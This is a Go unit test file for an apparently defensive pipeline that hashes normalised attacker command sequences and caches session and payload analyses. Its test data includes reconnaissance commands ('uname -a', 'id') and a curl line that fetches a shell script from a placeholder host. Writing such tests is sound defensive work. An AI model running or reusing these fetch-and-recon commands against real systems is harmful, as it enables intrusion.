package pipeline

import (
	"context"
	"encoding/json"
	"testing"
)

func TestNormalizedCommandSequenceHash(t *testing.T) {
	seqA := []string{"  uname   -a ; ", "", "curl -s http://example.invalid/x.sh"}
	seqB := []string{"uname -a", "curl   -s   http://example.invalid/x.sh;"}
	seqC := []string{"curl -s http://example.invalid/x.sh", "uname -a"}

	if NormalizedCommandSequenceHash(seqA) != NormalizedCommandSequenceHash(seqB) {
		t.Fatal("equivalent normalized command sequences should produce the same hash")
	}
	if NormalizedCommandSequenceHash(seqA) == NormalizedCommandSequenceHash(seqC) {
		t.Fatal("reordered command sequences must produce different hashes")
	}
}

func TestMemoryDedupStoreSessionAndPayload(t *testing.T) {
	ctx := context.Background()
	store := NewMemoryDedupStore()
	v1 := AnalysisVersion{ModelVersion: "model-v1", SandboxVersion: "sandbox-v1"}
	v2Model := AnalysisVersion{ModelVersion: "model-v2", SandboxVersion: "sandbox-v1"}
	v2Sandbox := AnalysisVersion{ModelVersion: "model-v1", SandboxVersion: "sandbox-v2"}

	hash := NormalizedCommandSequenceHash([]string{"uname -a", "id"})
	dup, err := store.IsDuplicate(ctx, hash)
	if err != nil || dup {
		t.Fatalf("IsDuplicate before store = (%v, %v), want (false, nil)", dup, err)
	}

	err = store.StoreSession(ctx, hash, CachedSessionAnalysis{
		CanonicalSessionID: "sess-1",
		LinkedSessions:     []string{"sess-1"},
		ModelVersion:       v1.ModelVersion,
		SandboxVersion:     v1.SandboxVersion,
		AnalysisJSON:       json.RawMessage(`{"intent":"reconnaissance"}`),
	})
	if err != nil {
		t.Fatalf("StoreSession: %v", err)
	}

	dup, err = store.IsDuplicate(ctx, hash)
	if err != nil || !dup {
		t.Fatalf("IsDuplicate after store = (%v, %v), want (true, nil)", dup, err)
	}

	if _, ok, err := store.LookupSession(ctx, hash, v2Model); err != nil || ok {
		t.Fatalf("LookupSession with changed model = (%v, %v), want (false, nil)", ok, err)
	}
	if _, ok, err := store.LookupSession(ctx, hash, v2Sandbox); err != nil || ok {
		t.Fatalf("LookupSession with changed sandbox = (%v, %v), want (false, nil)", ok, err)
	}

	if err := store.LinkSession(ctx, hash, v1, "sess-2"); err != nil {
		t.Fatalf("LinkSession: %v", err)
	}
	got, ok, err := store.LookupSession(ctx, hash, v1)
	if err != nil || !ok {
		t.Fatalf("LookupSession = (%v, %v, %v)", got, ok, err)
	}
	if len(got.LinkedSessions) != 2 || got.LinkedSessions[1] != "sess-2" {
		t.Errorf("unexpected LinkedSessions: %v", got.LinkedSessions)
	}

	sha := "abcdef123456"
	if err := store.StorePayload(ctx, CachedPayloadAnalysis{
		SHA256:         sha,
		SandboxVersion: "sandbox-v1",
		SeenInSessions: []string{"sess-1"},
		AnalysisJSON:   json.RawMessage(`{"format":"bash"}`),
	}); err != nil {
		t.Fatalf("StorePayload: %v", err)
	}
	if _, ok, err := store.LookupPayload(ctx, sha, "sandbox-v2"); err != nil || ok {
		t.Fatalf("LookupPayload with changed sandbox = (%v, %v), want (false, nil)", ok, err)
	}
	if err := store.LinkPayloadSession(ctx, "ABCDEF123456", "sandbox-v1", "sess-2"); err != nil {
		t.Fatalf("LinkPayloadSession: %v", err)
	}
	p, ok, err := store.LookupPayload(ctx, sha, "sandbox-v1")
	if err != nil || !ok {
		t.Fatalf("LookupPayload = (%v, %v, %v)", p, ok, err)
	}
	if len(p.SeenInSessions) != 2 {
		t.Errorf("unexpected SeenInSessions: %v", p.SeenInSessions)
	}
}
